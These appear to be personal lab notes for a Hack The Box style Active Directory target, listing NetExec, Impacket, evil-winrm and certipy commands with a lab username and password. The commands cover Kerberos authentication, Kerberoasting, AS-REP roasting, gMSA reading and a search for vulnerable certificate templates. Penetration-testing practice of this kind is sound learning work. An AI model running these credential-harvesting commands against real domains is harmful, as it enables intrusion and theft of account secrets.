1. enum
nxc smb dc1.ping.htb --generate-hosts-file hosts

nxc smb dc1.ping.htb --generate-krb5-file krb5.conf

// time skew error KRB_AP_ERR_SKEW 
ntpdate dc1.ping.htb

// -k is use kerberos auth
nxc smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k

// reffer to win secure book
getTGT.py ping.htb/c.roberts:AssumedBreach123

// check enum winrm
KRB5CCNAME=c.roberts.ccache evil-winrm-py -i dc1.ping.htb -k

// known what https://www.ibm.com/think/topics/kerberoasting
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --kerberoast kerberoastLDAP

// as rep roast
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --asreproast asreproastLDAP

// https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-managed-service-accounts/group-managed-service-accounts/group-managed-service-accounts-overview
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --gmsa

// show there’s a certificate authority set up on this DC and the CA name
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k -M adcs


KRB5CCNAME=c.roberts.ccache certipy find -vulnerable -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -ns 10.129.245.56